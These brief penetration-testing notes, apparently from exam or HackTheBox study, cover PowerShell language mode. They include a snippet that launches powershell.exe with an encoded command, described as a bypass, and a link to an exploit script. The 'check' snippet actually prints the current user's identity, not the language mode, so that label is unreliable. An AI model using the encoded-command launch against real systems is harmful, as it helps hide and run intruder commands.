### Check language mode
```powershell
[System.Security.Principal.WindowsIdentity]::GetCurrent().Name
```

### Bypass with start-process if full language mode
```powershell
[System.Diagnostics.Process]::Start("powershell.exe", "-e JA...<SNIP>...=")
```

* https://stackoverflow.com/questions/55356784/how-to-start-process-with-powershell-system-diagnostics-processstart-with-mo/55358583#55358583
* https://github.com/A1vinSmith/OSCP-PWK/blob/8e035ab6dca60bd06f62eb6dbe37ae1b42d60a68/HackTheBox/Windows/Remote/46153.py
* https://learn.microsoft.com/en-us/dotnet/api/system.diagnostics.process.start?view=net-7.0